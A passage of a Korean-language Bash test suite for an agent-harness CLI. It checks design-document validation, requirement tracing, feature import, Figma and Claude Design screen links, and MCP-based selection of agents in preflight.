  write_design docs/design/calc.md "사람 결정: 없음"
  assert_exit 0 h design check docs/design/calc.md
  assert_eq "$(h design check docs/design/calc.md --json | jq -c '{ok, problems, unresolved, warnings}')" '{"ok":true,"problems":[],"unresolved":[],"warnings":[]}'
}

# 문서가 여럿이면 문서 하나씩 보는 검사가 문서 사이의 겹침을 못 본다(현장 보고 J4)
test_design_check_all_looks_across_docs() {
  assert_exit 2 h design check --all   # 설계 폴더가 비었다
  write_design docs/design/calc.md "사람 결정: 없음"
  write_design docs/design/more.md "사람 결정: 없음"
  sed 's/calc-mul/more-mul/g; s/SR-302/SR-402/; s/SR-303/SR-403/' docs/design/more.md > d.tmp && mv d.tmp docs/design/more.md
  local out
  out="$(h design check --all --json)"
  assert_eq "$(jq -c '{ok, docs}' <<<"$out")" '{"ok":false,"docs":2}'
  assert_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "기능 id 'calc-sub' 가 문서 여럿에 있다(docs/design/calc.md, docs/design/more.md)"
  assert_contains "$(jq -r '.warnings | join(" ")' <<<"$out")" "요구 SR-301 를 문서 여럿이 추적한다(docs/design/calc.md, docs/design/more.md)"
  sed 's/calc-sub/more-sub/g' docs/design/more.md > d.tmp && mv d.tmp docs/design/more.md
  assert_exit 0 h design check --all
  assert_contains "$(h design trace --all)" "합계: 문서 2개 · 요구 6 · 기능에 이어짐 4 · 범위 밖 2 · 이어지지 않음 0"
  assert_contains "$(h design trace --all)" "문서 여럿이 추적하는 요구: SR-301(docs/design/calc.md, docs/design/more.md)"
  assert_eq "$(h design trace --all --json | jq -c '[.docs[].doc]')" '["docs/design/calc.md","docs/design/more.md"]'
  write_design docs/design/open.md "제안"
  assert_exit 1 h design check --all
  assert_contains "$(h design check --all --json | jq -r '.problems + [.unresolved[] | .doc] | join(" ")')" "docs/design/open.md"
}

test_design_check_requires_primary_requirement_source() {
  write_design docs/design/calc.md "결정됨" "" "파생"
  assert_exit 1 h design check docs/design/calc.md
  assert_contains "$(h design check docs/design/calc.md)" "1차 요구 문서가 없다"
}

test_design_check_rejects_unmapped_requirement() {
  write_design docs/design/calc.md "결정됨" "" "1차" "| SR-304 | SRS §3.4 | div | calc-div | 함수 존재 |"
  local out
  out="$(h design check docs/design/calc.md)"
  assert_contains "$out" "요구 SR-304 의 기능 'calc-div' 가 기능 분해에 없다"
  assert_contains "$out" "요구 SR-304 의 구성 요소 'div' 가 구성 요소 표에 없다"
}

test_design_check_warns_when_feature_carries_too_many_requirements() {
  local rows="" i
  for i in 1 2 3 4 5 6 7; do rows="$rows| SR-4$i | SRS §4 | sub | calc-sub | 함수 존재 |"$'\n'; done
  write_design docs/design/calc.md "결정됨" "" "1차" "$rows"
  assert_exit 0 h design check docs/design/calc.md "(경고는 막지 않는다)"
  assert_contains "$(h design check docs/design/calc.md)" "기능 calc-sub 가 요구 8개를 맡는다 (> 6)"
}

test_design_trace_summarizes_coverage() {
  write_design docs/design/calc.md "결정됨"
  local out
  out="$(h design trace docs/design/calc.md --json)"
  assert_eq "$(jq -c '{total, mapped, outOfScope}' <<<"$out")" '{"total":3,"mapped":2,"outOfScope":1}'
  assert_contains "$(h design trace docs/design/calc.md)" "요구 3개 — 기능에 이어짐 2 · 범위 밖 1 · 이어지지 않음 0"
}

test_design_check_lists_pending_human_decisions() {
  write_design docs/design/calc.md "사람 결정 필요"
  assert_exit 1 h design check docs/design/calc.md
  assert_eq "$(h design check docs/design/calc.md --json | jq -c '.unresolved')" '[{"id":"D2","decision":"저장 방식","options":"없음 · 로컬 저장소"}]'
}

test_design_check_requires_verification_per_component() {
  write_design docs/design/calc.md "결정됨" sub
  assert_contains "$(h design check docs/design/calc.md)" "구성 요소 'sub' 의 검증 방법이 없다"
}

test_design_check_rejects_unknown_decision_status() {
  write_design docs/design/calc.md "아마도"
  assert_contains "$(h design check docs/design/calc.md)" "결정 D2 의 상태가 올바르지 않다"
}

# write_design_group <폴더> — 통과하는 설계 묶음 (README + calc-sub.md + calc-mul.md)
write_design_group() {
  local dir="$1"
  mkdir -p "$dir"
  cat > "$dir/README.md" <<'DOC'
# 설계 묶음: calc

## 요구 원천

| 문서 | 판·날짜 | 종류 | 범위 |
|---|---|---|---|
| docs/SRS.md | v1.2 · 2026-09-01 | 1차 | §3 연산 |

## 완성 정의

사용자가 두 수의 차와 곱을 얻는다.

## UX·레퍼런스

없음 (화면이 없다)

## 범위 밖

나눗셈.

## 현재 상태

src/math.js 에 add 만 있다. 함수는 named export 로 둔다.

## 설계 결정

| ID | 결정 | 선택 | 근거 기준 | 상태 | 이유 |
|---|---|---|---|---|---|
| D1 | 모듈 형식 | ES 모듈 | C5 | 결정됨 | 저장소가 이미 쓴다 |
| D2 | 정수만 받는가 | 정수만 | C2 | 사람 결정: 정수만 | 소수는 다음 판 |

## 기능 분해

| id | 설명 | acceptance | 화면 | 앞 기능 |
|---|---|---|---|---|
| calc-sub | 빼기 함수 | `grep -q "const sub" src/math.js` | - | - |
| calc-mul | 곱하기 함수 | `grep -q "const mul" src/math.js` | - | calc-sub |

## 요구 추적

| 요구 ID | 출처 | 기능 |
|---|---|---|
| SR-301 | SRS §3.1 | calc-sub |
| SR-302 | SRS §3.2 | calc-mul |
| SR-303 | SRS §3.3 | 범위 밖 |
DOC
  write_feature_file "$dir" calc-sub sub SR-301
  write_feature_file "$dir" calc-mul mul SR-302
}

# write_feature_file <폴더> <기능 id> <함수> <요구 ID>
write_feature_file() {
  cat > "$1/$2.md" <<DOC
# 기능 상세 설계: $2

## 목표

두 정수를 받아 $3 결과를 돌려준다.

## 요구와 인수 기준

| 요구 ID | 내용 | 인수 기준 |
|---|---|---|
| $4 | 두 정수의 $3 를 돌려준다 | $3(5, 3) 을 부르면 결과가 나온다 |

## 현재 코드

src/math.js:1 — add 가 named export 로 있다. 같은 모양으로 둔다.

## 구성 요소

| 구성 요소 | 파일 | 역할 | 왜 필요한가 | 근거 기준 |
|---|---|---|---|---|
| $3 | src/math.js | 계산 | $4 | C1 |

## 인터페이스

\`\`\`js
export const $3 = (a, b) => number  // a, b 는 정수, 아니면 TypeError
\`\`\`

## 데이터

없음 — 저장하지 않는다.

## 연산 명세

### $3

입력: 정수 a, b. 출력: 정수.

| 케이스 | 입력 | 기대 |
|---|---|---|
| 양수 | 5, 3 | 정해진 값 |
| 0 | 0, 0 | 0 |
| 정수 아님 | 1.5, 2 | TypeError |

## 처리 흐름

없음 — 함수 호출 한 번이다.

## 오류 처리

| 상황 | 감지 | 응답 · 코드 | 보이는 것 | 기록 |
|---|---|---|---|---|
| 정수가 아님 | Number.isInteger | TypeError | - | - |

## 화면·상태

없음 — 화면이 없다.

## 설계 결정

| ID | 결정 | 선택 | 근거 기준 | 상태 | 이유 |
|---|---|---|---|---|---|
| D2 | 정수만 받는가 | 정수만 | C2 | 사람 결정: 정수만 | 소수는 다음 판 |

## 검증 계획

| 구성 요소 | 수준 | 케이스 · 시나리오 | 명령 | 요구 ID |
|---|---|---|---|---|
| $3 | 인수 | 함수가 있다 | \`grep -q "const $3" src/math.js\` | $4 |

## 구현 순서

1. 케이스를 테스트로 옮긴다
2. $3 를 구현한다 — acceptance 가 통과한다

## 하지 않는 것

나눗셈.
DOC
}

# 설계 묶음: README(공통) + 기능마다 상세 설계 파일. 구현자 · 검증자는 자기 기능 파일만 읽는다
test_design_group_passes_and_imports_feature_files() {
  write_design_group docs/design/calc
  assert_exit 0 h design check docs/design/calc
  assert_eq "$(h design check docs/design/calc/calc-sub.md --json | jq -c '{ok, problems, unresolved, warnings}')" '{"ok":true,"problems":[],"unresolved":[],"warnings":[]}' "(기능 파일을 주면 그 묶음을 본다)"
  assert_contains "$(h design trace docs/design/calc)" "요구 3개 — 기능에 이어짐 2 · 범위 밖 1 · 이어지지 않음 0" "(README 의 요구 추적은 열이 셋)"
  assert_eq "$(h design features docs/design/calc --json | jq -c 'map(.designDoc)')" '["docs/design/calc/calc-sub.md","docs/design/calc/calc-mul.md"]'
  # 기능 파일에만 있는 사람 결정은 그 기능에만 붙는다 (README 의 것은 모든 기능에, 같은 ID 는 하나)
  sed -i.bak 's/^| D2 | 정수만 받는가 | 정수만 | C2 | 사람 결정: 정수만 | 소수는 다음 판 |$/&\
| D5 | 넘침 | 예외 | C2 | 사람 결정: 예외 | 조용히 틀리지 않게 |/' docs/design/calc/calc-mul.md && rm -f docs/design/calc/calc-mul.md.bak
  assert_exit 0 h design import docs/design/calc
  assert_eq "$(field_of calc-sub designDoc)" "docs/design/calc/calc-sub.md"
  assert_eq "$(field_of calc-mul designDoc)" "docs/design/calc/calc-mul.md"
  assert_eq "$(jq -c '[.features[] | [.decisions[].question]]' .harness/features.json)" '[["D2 정수만 받는가"],["D2 정수만 받는가","D5 넘침"]]'
  assert_contains "$(h prompt implement calc-mul)" "상세 설계: docs/design/calc/calc-mul.md — 이 기능만의 설계 파일이다. 이 파일만 읽고 그대로 따른다"
  assert_contains "$(h prompt implement calc-mul)" "- D5 넘침 → 예외 (이유: 조용히 틀리지 않게)"
  assert_contains "$(h prompt review calc-mul --mode loop)" "이 기능만의 상세 설계 파일이다. 이 파일만 읽는다."
  local context
  context="$(h design review-context docs/design/calc)"
  assert_contains "$context" "# 기능 설계: docs/design/calc/calc-mul.md" "(독립 설계 검토는 README 와 기능 파일 모두를 본다)"
  assert_contains "$context" "| D5 | 넘침 | 예외 |"
}

test_design_group_requires_detailed_feature_files() {
  write_design_group docs/design/calc
  local d=docs/design/calc out
  rm -f "$d/calc-mul.md"; echo "옛 기능" > "$d/old.md"
  sed -i.bak -e '/^| 0 | 0, 0 | 0 |$/d' \
             -e 's/^없음 — 저장하지 않는다\.$/없음/' \
             -e 's/^| D2 | 정수만 받는가 | 정수만 | C2 | 사람 결정: 정수만 | 소수는 다음 판 |$/| D2 | 정수만 받는가 | 소수도 | C2 | 결정됨 | - |\
| D9 | 반올림 | 버림 · 반올림 | C2 | 사람 결정 필요 | - |/' \
             -e 's/^\(| sub | 인수 | 함수가 있다 | .*\) SR-301 |$/\1 - |/' "$d/calc-sub.md" && rm -f "$d/calc-sub.md.bak"
  out="$(h design check "$d" --json)"
  assert_eq "$(jq -r .ok <<<"$out")" "false"
  assert_contains "$(jq -r '.problems | join("\n")' <<<"$out")" "기능 calc-mul 의 설계 파일이 없다: calc-mul.md (harness design new calc --features"
  assert_contains "$(jq -r '.problems | join("\n")' <<<"$out")" "기능 분해에 없는 기능 파일이다: old.md"
  assert_contains "$(jq -r '.problems | join("\n")' <<<"$out")" "calc-sub.md: 연산 'sub' 의 케이스가 2개다 — 정상 · 경계 · 오류를 넣어 3개 이상"
  assert_contains "$(jq -r '.problems | join("\n")' <<<"$out")" 'calc-sub.md: ## 데이터: "없음" 이면 왜 없는지 함께 적는다'
  assert_contains "$(jq -r '.problems | join("\n")' <<<"$out")" "calc-sub.md: 결정 D2 가 README 와 다르다 — 공통 결정은 같은 선택 · 상태로 적는다 (README: 정수만 / 사람 결정: 정수만)"
  assert_contains "$(jq -r '.problems | join("\n")' <<<"$out")" "calc-sub.md: 요구 SR-301 의 인수 확인이 검증 계획에 없다"
  assert_eq "$(jq -c '.unresolved' <<<"$out")" '[{"id":"D9 (calc-sub.md)","decision":"반올림","options":"버림 · 반올림"}]'
  # 요구 추적과 기능 파일의 요구가 어긋나면 잡는다 — 구현자는 README 를 읽지 않는다
  write_design_group "$d"; rm -f "$d/old.md"
  sed -i.bak 's/^| SR-302 | SRS §3.2 | calc-mul |$/| SR-302 | SRS §3.2 | calc-sub, calc-mul |/' "$d/README.md" && rm -f "$d/README.md.bak"
  out="$(h design check "$d")"
  assert_contains "$out" "calc-sub.md: 요구 SR-302 가 README 요구 추적에서 이 기능에 이어졌는데 '요구와 인수 기준' 표에 없다"
  sed -i.bak 's/^| SR-302 | SRS §3.2 | calc-sub, calc-mul |$/| SR-302 | SRS §3.2 | calc-mul |/' "$d/README.md" && rm -f "$d/README.md.bak"
  sed -i.bak 's/^| SR-301 | 두 정수의 sub 를 돌려준다 | .*$/| SR-301 | 두 정수의 sub 를 돌려준다 | |\
| SR-999 | 없는 요구 | 무엇 |/' "$d/calc-sub.md" && rm -f "$d/calc-sub.md.bak"
  out="$(h design check "$d")"
  assert_contains "$out" "calc-sub.md: 요구 SR-301 의 인수 기준이 비어 있다"
  assert_contains "$out" "calc-sub.md: 요구 SR-999 는 README 요구 추적에서 이 기능에 이어지지 않았다"
  # 판단이 없는 기능은 연산 명세를 "없음 — 이유" 로 둔다. 소제목 없이 표만 두면 막는다
  write_design_group "$d"
  awk '/^## 연산 명세/ { print; print ""; print "없음 — 값을 옮기기만 한다."; skip = 1; next } /^## / { skip = 0 } !skip' "$d/calc-mul.md" > d.tmp && mv d.tmp "$d/calc-mul.md"
  assert_exit 0 h design check "$d"
  awk '/^## 연산 명세/ { print; print ""; print "| 케이스 | 입력 | 기대 |"; print "|---|---|---|"; print "| a | b | c |"; skip = 1; next } /^## / { skip = 0 } !skip' "$d/calc-mul.md" > d.tmp && mv d.tmp "$d/calc-mul.md"
  assert_contains "$(h design check "$d")" "calc-mul.md: ## 연산 명세: 연산마다 \"### 연산 이름\" 소제목과 케이스 표를 둔다"
}

# 결정 표가 크면(현장: README 결정 표 47KB) 공통 결정 대조가 표를 읽다 끊어 앞 단계가 SIGPIPE 를 받았다.
#   pipefail 아래에서 대입문이 실패해 design check 가 아무 출력 없이 exit 141 로 끝났다(현장 보고 Z4, 트러블슈팅 T11)
test_design_check_reads_large_decision_tables() {
  local d=docs/design/calc
  write_design_group "$d"
  local reason rows='' n
  reason="$(printf '이유를 길게 적는다. %.0s' $(seq 1 60))"
  for n in $(seq 10 69); do rows+="| D$n | 결정 $n | 선택 $n | C1 | 결정됨 | $reason |"$'\n'; done
  ROWS="$rows" awk '{ print } /^\| D2 \|/ { printf "%s", ENVIRON["ROWS"] }' "$d/README.md" > d.tmp && mv d.tmp "$d/README.md"   # awk -v 값에는 줄바꿈을 넣을 수 없다
  [[ "$(wc -c < "$d/README.md")" -gt 65536 ]] || fail "시험 표가 파이프 버퍼보다 작다"
  local out code=0
  out="$(h design check "$d" 2>&1)" || code=$?
  assert_eq "$code" "0" "(큰 결정 표에서도 검사가 끝까지 돈다: $out)"
  sed -i.bak 's/^| D2 | 정수만 받는가 | 정수만 | C2 | 사람 결정: 정수만 | 소수는 다음 판 |$/| D2 | 정수만 받는가 | 소수도 | C2 | 결정됨 | - |/' "$d/calc-sub.md" && rm -f "$d/calc-sub.md.bak"
  assert_contains "$(h design check "$d" 2>&1)" "calc-sub.md: 결정 D2 가 README 와 다르다" "(큰 표에서도 대조는 그대로 한다)"
}

# 파이프 끝에서 먼저 끝내는 소비자(head · grep -q · grep -m · awk 의 exit)는 앞 단계가 크면 SIGPIPE 를 일으켜,
#   pipefail 아래에서 대입문 · 조건이 실패로 뒤집힌다(트러블슈팅 T11). 하네스 코드에 다시 생기지 않게 막는다.
#   끝까지 읽게 쓴다: awk 'NR == 1' · !found 로 하나만, 있는지만 볼 때는 출력을 받은 뒤 grep … <<<"$(…)".
test_no_early_exit_consumer_after_pipe() {
  local hits
  hits="$(cd "$HARNESS_DIR" && grep -rnE '\|[[:space:]]*(head\b|grep -[a-zA-Z]*[qm]|awk[^|]*\bexit\b)' \
    lib commands bin hooks git-hooks guard adapters install.sh 2>/dev/null | grep -vE '^[^:]+:[0-9]+:[[:space:]]*#' | grep -v 'END' || true)"
  assert_eq "$hits" "" "(파이프 끝에서 먼저 끝내는 소비자)"
}

test_design_new_features_scaffolds_missing_files() {
  h design new calc >/dev/null
  assert_exit 2 h design new calc --features "(기능 분해가 비었다)"
  write_design_group docs/design/calc
  rm -f docs/design/calc/calc-mul.md
  sed -i.bak 's#^| calc-mul | 곱하기 함수 | `grep -q "const mul" src/math.js` | - |#| calc-mul | 곱하기 함수 | `grep -q "const mul" src/math.js` | https://figma.com/f?node-id=1-2 |#' docs/design/calc/README.md && rm -f docs/design/calc/README.md.bak
  local before
  before="$(cat docs/design/calc/calc-sub.md)"
  assert_eq "$(h design new calc --features)" "docs/design/calc/calc-mul.md" "(없는 파일만 만든다)"
  assert_eq "$(cat docs/design/calc/calc-sub.md)" "$before" "(있는 파일은 건드리지 않는다)"
  local made=docs/design/calc/calc-mul.md
  assert_eq "$(head -1 "$made")" "# 기능 상세 설계: calc-mul"
  assert_contains "$(cat "$made")" "설명: 곱하기 함수"
  assert_contains "$(cat "$made")" "화면(Figma): https://figma.com/f?node-id=1-2"
  assert_contains "$(cat "$made")" "| SR-302 |  |  |" "(요구 추적에서 이 기능에 이은 요구를 미리 넣는다)"
  assert_contains "$(h design check docs/design/calc)" "calc-mul.md: 요구 SR-302 의 인수 기준이 비어 있다" "(채우기 전에는 막는다)"
  assert_contains "$(h design check docs/design/calc)" "calc-mul.md: 절이 비어 있다: ## 목표" "(미리 넣은 설명 · Figma 는 머리글에 있어 절을 채운 것으로 치지 않는다 — 트러블슈팅 T6)"
  assert_contains "$(h design check docs/design/calc)" "calc-mul.md: 절이 비어 있다: ## 화면·상태"
  assert_contains "$(h design check docs/design/calc)" "calc-mul.md: 안내 주석(<!-- -->)이 남아 있다"
  assert_eq "$(h design new calc --features)" "기능 분해의 기능마다 파일이 이미 있다"
}

test_design_check_all_reads_groups_and_old_docs() {
  write_design docs/design/old.md "사람 결정: 없음"
  write_design_group docs/design/calc
  printf '# 설계 폴더 안내\n' > docs/design/notes.md.txt
  mkdir -p docs/design/adr && printf '# 결정 기록\n' > docs/design/adr/README.md
  local out
  out="$(h design check --all --json)"
  assert_eq "$(jq -r .docs <<<"$out")" "2" "(묶음 README 와 예전 문서 — 묶음 표시가 없는 README 는 묶음이 아니다)"
  assert_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "기능 id 'calc-sub' 가 문서 여럿에 있다(docs/design/calc/README.md, docs/design/old.md)"
  assert_eq "$(h design trace --all --json | jq -c '[.docs[].doc]')" '["docs/design/calc/README.md","docs/design/old.md"]'
  assert_exit 2 h design check docs/design/adr "(묶음이 아닌 폴더)"
}

test_design_import_refuses_until_decisions_are_made() {
  write_design docs/design/calc.md "사람 결정 필요"
  assert_exit 1 h design import docs/design/calc.md
  assert_eq "$(jq '.features | length' .harness/features.json)" "0"
}

test_design_import_adds_features_with_design_reference() {
  write_design docs/design/calc.md "사람 결정: 없음"
  assert_exit 0 h design import docs/design/calc.md
  assert_eq "$(jq -r '[.features[].id] | join(",")' .harness/features.json)" "calc-sub,calc-mul"
  assert_eq "$(field_of calc-mul acceptance)" 'grep -q "const mul" src/math.js || exit 1' "(이스케이프된 파이프 복원)"
  assert_eq "$(field_of calc-sub designDoc)" "docs/design/calc.md"
  assert_contains "$(h design import docs/design/calc.md)" "건너뜀 2개"
}

test_design_import_carries_human_decisions_into_features() {
  write_design docs/design/calc.md "사람 결정: 로컬 저장소"
  h design import docs/design/calc.md >/dev/null
  assert_eq "$(jq -c '.features[0].decisions' .harness/features.json)" '[{"question":"D2 저장 방식","answer":"로컬 저장소"}]'
  assert_contains "$(h feature brief calc-sub)" "- D2 저장 방식 → 로컬 저장소" "(구현 지시문에 자동으로 들어간다)"
}

# 기능 분해의 "화면" 칸 (Figma 노드 링크). 칸이 없는 예전 문서도 그대로 읽힌다.
add_screen_column() {  # add_screen_column <doc> <calc-sub 화면> <calc-mul 화면>
  sed -i.bak -e "/^| calc-sub |/ s#\$# $2 |#" -e "/^| calc-mul |/ s#\$# $3 |#" "$1" && rm -f "$1.bak"
}

test_design_import_carries_figma_screen() {
  write_design docs/design/calc.md "사람 결정: 없음"
  add_screen_column docs/design/calc.md "https://www.figma.com/design/abc?node-id=1-2" "-"
  assert_exit 0 h design check docs/design/calc.md
  h design import docs/design/calc.md >/dev/null
  assert_eq "$(field_of calc-sub figma)" "https://www.figma.com/design/abc?node-id=1-2"
  assert_eq "$(jq -r '.features[1] | has("figma")' .harness/features.json)" "false" "(- 는 화면 없음)"
  assert_contains "$(h feature list)" "[Figma]"
}

test_design_check_rejects_screen_that_is_not_a_link() {
  write_design docs/design/calc.md "사람 결정: 없음"
  add_screen_column docs/design/calc.md "메인 화면" "-"
  assert_exit 1 h design check docs/design/calc.md
  assert_contains "$(h design check docs/design/calc.md)" "기능 calc-sub 의 화면은 Figma · Claude Design 링크"
}

# ── Claude Design 화면 (docs/design/claude-design.md) ────────────────
#   설계 단계의 Claude 가 Artifact 로 만든 화면의 파일 사본을 저장소에 두고, 원장에 링크와 사본 폴더를 붙인다.
#   루프는 사본을 Read 로만 읽는다 — Artifact 도구는 에이전트마다 약 23,500 토큰이라 루프에 주지 않는다(설계 결정 D1)
CD_LINK="https://claude.ai/artifact/TestOnly0000000000000000"
make_screens() {  # make_screens <폴더> → 화면 · 캔버스 파일 둘
  mkdir -p "$1"
  printf '<div style="color: #2349C9">할 일</div>\n' > "$1/Main.dc.html"
  printf '{"v":3}\n' > "$1/canvas.json"
}

test_claude_design_attaches_screens_to_feature() {
  mkdir -p design/app && echo '# 설계' > design/app/home.md
  make_screens design/app/screens/home
  h feature add --id home --desc 홈 --acceptance true --design design/app/home.md --claude-design "$CD_LINK" >/dev/null
  assert_eq "$(jq -c '.features[] | select(.id == "home") | .claudeDesign' .harness/features.json)" \
    "{\"link\":\"$CD_LINK\",\"screens\":\"design/app/screens/home\"}" "(설계 문서 옆 screens/<id> 가 기본)"
  assert_contains "$(h feature list)" "[Claude Design]"
  make_screens ui/home
  h feature add --id home2 --desc 홈2 --acceptance true --claude-design "https://claude.ai/code/artifact/abc" --screens ./ui/home >/dev/null
  assert_eq "$(jq -r '.features[] | select(.id == "home2") | .claudeDesign.screens' .harness/features.json)" "ui/home"
  # 링크 모양
  assert_contains "$(h feature add --id x1 --desc x --acceptance true --claude-design "https://www.figma.com/design/x?node-id=1-2" --screens ui/home 2>&1)" "Figma 면 --figma"
  assert_exit 2 h feature add --id x2 --desc x --acceptance true --claude-design "claude.ai/artifact/abc" --screens ui/home
  assert_exit 2 h feature add --id x3 --desc x --acceptance true --claude-design "https://claude.ai/artifact/abc/files" --screens ui/home
  # 사본 폴더
  assert_contains "$(h feature add --id x4 --desc x --acceptance true --claude-design "$CD_LINK" 2>&1)" "--design 이나 --screens"
  mkdir -p design/app/screens/empty
  assert_contains "$(h feature add --id empty --desc x --acceptance true --design design/app/home.md --claude-design "$CD_LINK" 2>&1)" \
    "사본이 없다: design/app/screens/empty"
  assert_contains "$(h feature add --id x5 --desc x --acceptance true --claude-design "$CD_LINK" --screens ../outside 2>&1)" "프로젝트 안"
  assert_exit 2 h feature add --id x6 --desc x --acceptance true --screens ui/home "(사본 폴더만으로는 붙이지 않는다)"
  # 화면 기준은 하나
  assert_contains "$(h feature add --id x7 --desc x --acceptance true --figma "https://www.figma.com/design/x" --claude-design "$CD_LINK" --screens ui/home 2>&1)" \
    "화면 기준은 하나다"
  h feature add --id fig --desc 피그마 --acceptance true --figma "https://www.figma.com/design/x" >/dev/null
  assert_exit 2 h feature edit fig --claude-design "$CD_LINK" --screens ui/home
  h feature edit fig --figma '' --claude-design "$CD_LINK" --screens ui/home >/dev/null
  assert_eq "$(jq -c '.features[] | select(.id == "fig") | [.figma // null, .claudeDesign.screens]' .harness/features.json)" '[null,"ui/home"]'
  h feature edit fig --claude-design '' >/dev/null
  assert_eq "$(jq -c '.features[] | select(.id == "fig") | .claudeDesign // null' .harness/features.json)" 'null' "(빈 값이면 지운다)"
  assert_eq "$(jq '[.features[] | select(.id | startswith("x"))] | length' .harness/features.json)" "0" "(검사에 걸린 기능은 원장에 들어가지 않는다)"
}

# 사본이 계약이라, 바꾸면 받은 판정의 근거가 사라진다 — 설계 문서를 바꿀 때처럼 게이트부터 다시(설계 결정 D4)
test_claude_design_change_reopens_judged_feature() {
  make_screens ui/home
  add_feature home "홈" 'true'
  h feature verify home >/dev/null 2>&1
  assert_eq "$(status_of home)" "verified"
  h feature edit home --claude-design "$CD_LINK" --screens ui/home >/dev/null
  assert_eq "$(status_of home)" "pending"
}

test_claude_design_reaches_brief_and_review() {
  mkdir -p design/app && echo '# 설계' > design/app/home.md
  make_screens design/app/screens/home
  h feature add --id home --desc 홈 --acceptance true --design design/app/home.md --claude-design "$CD_LINK" >/dev/null
  local brief review
  brief="$(h prompt implement home)"
  assert_contains "$brief" "[화면 기준 — Claude Design 사본] design/app/screens/home"
  assert_contains "$brief" "- design/app/screens/home/Main.dc.html"
  assert_contains "$brief" "- design/app/screens/home/canvas.json"
  assert_contains "$brief" "Read 로 읽어"
  assert_contains "$brief" "사본을 고치지 않는다"
  assert_contains "$brief" "원본(사람이 보는 것): $CD_LINK"
  review="$(h prompt review home)"
  assert_contains "$review" "## 화면 기준 (Claude Design 사본): design/app/screens/home"
  assert_contains "$review" "- design/app/screens/home/Main.dc.html"
  rm -rf design/app/screens/home
  assert_contains "$(h prompt implement home)" "사본 파일이 없다" "(루프 중 사본이 지워지면 추측하지 않게 알린다)"
  assert_contains "$(h prompt review home)" "사본 파일이 없다"
}

test_design_import_routes_claude_design_screens() {
  write_design docs/design/calc.md "사람 결정: 없음"
  add_screen_column docs/design/calc.md "$CD_LINK" "https://www.figma.com/design/abc?node-id=1-2"
  assert_exit 1 h design check docs/design/calc.md "(사본이 없으면 막는다)"
  assert_contains "$(h design check docs/design/calc.md)" "기능 calc-sub 의 Claude Design 사본이 없다: docs/design/screens/calc-sub"
  make_screens docs/design/screens/calc-sub
  assert_exit 0 h design check docs/design/calc.md
  h design import docs/design/calc.md >/dev/null
  assert_eq "$(jq -c '.features[] | select(.id == "calc-sub") | [.claudeDesign.link, .claudeDesign.screens, .figma // null]' .harness/features.json)" \
    "[\"$CD_LINK\",\"docs/design/screens/calc-sub\",null]"
  assert_eq "$(field_of calc-mul figma)" "https://www.figma.com/design/abc?node-id=1-2" "(그 밖의 https 링크는 지금처럼 Figma)"
  # 설계 묶음 — 새 기능 파일 머리에 어느 화면인지 적는다
  h design new shop >/dev/null
  write_design_group docs/design/shop
  rm -f docs/design/shop/calc-mul.md
  sed -i.bak 's#^| calc-mul | 곱하기 함수 | `grep -q "const mul" src/math.js` | - |#| calc-mul | 곱하기 함수 | `grep -q "const mul" src/math.js` | '"$CD_LINK"' |#' docs/design/shop/README.md && rm -f docs/design/shop/README.md.bak
  h design new shop --features >/dev/null
  assert_contains "$(cat docs/design/shop/calc-mul.md)" "화면(Claude Design): $CD_LINK — 사본: docs/design/shop/screens/calc-mul/"
}

test_figma_feature_carries_node_to_both_prompts() {
  h feature add --id home --desc "홈 화면" --acceptance true --figma "https://www.figma.com/design/abc?node-id=3-4" >/dev/null
  assert_contains "$(h prompt implement home)" "[화면 기준 — Figma] https://www.figma.com/design/abc?node-id=3-4"
  assert_contains "$(h prompt implement home)" "Figma 를 열 수 없으면 추측해서 만들지 않는다"
  assert_contains "$(h prompt review home)" "## 화면 기준 (Figma): https://www.figma.com/design/abc?node-id=3-4"
  add_feature plain "화면 없음" 'true'
  [[ "$(h prompt implement plain)" != *"화면 기준"* ]] || fail "화면 없는 기능에 Figma 지시가 붙었다"
}

# 화면을 MCP 로 확인하는 검증은 그 MCP 만 가진 정의로 — 기본 에이전트는 켜진 MCP 를 모두 물려받아 시작 문맥이 다섯 배쯤 컸다
test_preflight_offers_browser_reviewer_only_for_its_mcp() {
  recommend_playwright
  add_feature a "첫째" 'true'
  git add -A && git commit -qm "add a"
  local bin
  bin="$(fake_claude_bin 'plugin:playwright:playwright: npx @playwright/mcp - ✔ Connected')"
  assert_eq "$(PATH="$bin:$PATH" h feature preflight --json | jq -r '.agents.browserReviewer')" "agent-harness:harness-browser-reviewer"
  bin="$(fake_claude_bin 'playwright: npx @playwright/mcp - ✗ Failed')"
  assert_eq "$(PATH="$bin:$PATH" h feature preflight --json | jq -r '.agents | has("browserReviewer")')" "false" "(연결되지 않았으면 주지 않는다)"
  jq '.mcp.recommended += [{name: "mobile", detect: "^mobile$", purpose: "앱 화면", install: "x", reviewHint: "앱 화면을 연다"}]' .harness/project.json > p && mv p .harness/project.json
  git commit -qam "다른 MCP 도 권함"
  bin="$(fake_claude_bin "$(printf '%s\n%s' 'playwright: npx @playwright/mcp - ✔ Connected' 'mobile: npx m - ✔ Connected')")"
  assert_eq "$(PATH="$bin:$PATH" h feature preflight --json | jq -r '.agents | has("browserReviewer")')" "false" "(그 정의가 갖지 않은 MCP 의 지시도 붙으면 기본 에이전트로)"
  assert_contains "$(cat "$ROOT/agents/harness-browser-reviewer.md")" "tools: Bash, Read, Grep, Glob, mcp__playwright, mcp__plugin_playwright_playwright"
}

test_preflight_offers_figma_agents_only_with_figma_mcp() {
  h feature add --id home --desc "홈 화면" --acceptance true --figma "https://www.figma.com/design/abc?node-id=3-4" >/dev/null
  git add -A && git commit -qm "add home"
  local with without
  with="$(fake_claude_bin 'figma: npx -y figma-developer-mcp --stdio - ✔ Connected')"
  assert_eq "$(PATH="$with:$PATH" h feature preflight --json | jq -r '.agents.figmaImplementer + " " + .agents.figmaReviewer')" \
    "agent-harness:harness-figma-implementer agent-harness:harness-figma-reviewer"
  without="$(fake_claude_bin 'figma-other: npx x - ✔ Connected')"
  local out
  out="$(PATH="$without:$PATH" h feature preflight --json)"
  assert_eq "$(jq -r '.agents | has("figmaImplementer")' <<<"$out")" "false" "(아는 이름의 Figma MCP 가 없으면 기본 에이전트)"
  assert_contains "$(jq -r '.notes | join(" ")' <<<"$out")" "Figma 링크가 있는 기능(home): Figma MCP"
}

test_figma_agent_definitions_match_known_servers() {
  local servers server tool file
  servers="$(sed -n 's/^readonly FIGMA_MCP_SERVERS="\(.*\)"$/\1/p' "$ROOT/lib/agents.sh")"
  [[ -n "$servers" ]] || fail "FIGMA_MCP_SERVERS 를 찾지 못했다"
